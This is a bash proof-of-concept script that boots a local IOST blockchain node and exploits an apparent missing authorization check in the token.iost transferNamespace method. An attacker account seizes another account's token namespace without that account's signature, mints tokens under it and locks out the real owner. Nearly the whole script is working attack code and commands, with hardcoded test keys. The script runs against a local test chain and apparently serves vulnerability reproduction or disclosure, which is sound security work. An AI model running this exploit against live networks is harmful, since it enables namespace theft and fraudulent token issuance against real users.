#!/usr/bin/env bash
# zzns: token.iost transferNamespace missing RequireAuth -> steal another account's token namespace
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
PROD_KEY="1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iwNS --expiration 90)
rm -rf /tmp/iwNS; mkdir -p /tmp/iwNS
PIDF=/tmp/nodeNS.pid
sep() { echo; echo "===== $* ====="; }
pid() { cat "$PIDF" 2>/dev/null; }
head_blk() { curl -s -m 5 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | python3 -c "import sys,json;print(json.load(sys.stdin).get('head_block'))" 2>/dev/null; }

cat > /tmp/ns.yml <<YML
acc:
  id: producer000
  seckey: "$PROD_KEY"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
db:
  ldbpath: storageNS
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pNS
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsNS
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageNS p2pNS logsNS; mkdir -p storageNS p2pNS logsNS
(./bin/iserver -f /tmp/ns.yml > nodeNS.log 2>&1 & echo $! > "$PIDF")
for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
sleep 6
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" sys gas-pledge 200 --account admin 2>&1 | tail -1
"${IW[@]}" sys ram-buy 200000 --account admin 2>&1 | tail -1
sleep 3

sep "create issuerone and attacker000 accounts"
timeout 120 "${IW[@]}" account create issuerone --account admin --initial_balance 50 --initial_gas_pledge 60 --initial_ram 20000 2>&1 | tail -2
sleep 3
timeout 120 "${IW[@]}" account create attacker000 --account admin --initial_balance 50 --initial_gas_pledge 60 --initial_ram 20000 2>&1 | tail -2
sleep 3
echo "alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"

sep "step1 (issuerone): create namespaced token issuerone.tk"
OUT=$("${IW[@]}" call token.iost create '["issuerone.tk","issuerone",100,{"decimal":2}]' --account issuerone --gas_limit 4000000 2>&1); echo "$OUT" | tail -6
sleep 4
echo "alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"
curl -s -m 5 -X POST 127.0.0.1:30001/getContractStorage \
  -d '{"id":"token.iost","key":"NSissuerone"}' | head -c 400; echo

sep "step2 control (attacker000): create token in issuerone namespace -> expect permission denied"
OUT=$("${IW[@]}" call token.iost create '["issuerone.fake","attacker000",100,{"decimal":2}]' --account attacker000 --gas_limit 4000000 2>&1); echo "$OUT" | tail -6
sleep 4
echo "alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"

sep "step3 (attacker000): transferNamespace issuerone ns -> attacker000, NO signature from issuerone"
OUT=$("${IW[@]}" call token.iost transferNamespace '["issuerone","issuerone","attacker000"]' --account attacker000 --gas_limit 4000000 2>&1); echo "$OUT" | tail -8
sleep 4
echo "alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"
curl -s -m 5 -X POST 127.0.0.1:30001/getContractStorage \
  -d '{"id":"token.iost","key":"NSissuerone"}' | head -c 400; echo

sep "step4 (attacker000): create token issuerone.fake2 in stolen namespace -> expect SUCCESS"
OUT=$("${IW[@]}" call token.iost create '["issuerone.fake2","attacker000",100,{"decimal":2}]' --account attacker000 --gas_limit 4000000 2>&1); echo "$OUT" | tail -6
sleep 4
echo "alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"

sep "step5 (issuerone): create token issuerone.own2 in own (stolen) namespace -> expect permission denied"
OUT=$("${IW[@]}" call token.iost create '["issuerone.own2","issuerone",100,{"decimal":2}]' --account issuerone --gas_limit 4000000 2>&1); echo "$OUT" | tail -6
sleep 4
echo "alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"

sep "receipts/balances: token supply issuerone.fake2 (attacker-minted)"
"${IW[@]}" call token.iost totalSupply '["issuerone.fake2"]' 2>&1 | tail -3
"${IW[@]}" call token.iost balanceOf '["issuerone.fake2","attacker000"]' 2>&1 | tail -3

sep "FINAL alive=$(kill -0 "$(pid)" 2>/dev/null && echo yes || echo no) head=$(head_blk)"
kill "$(pid)" 2>/dev/null
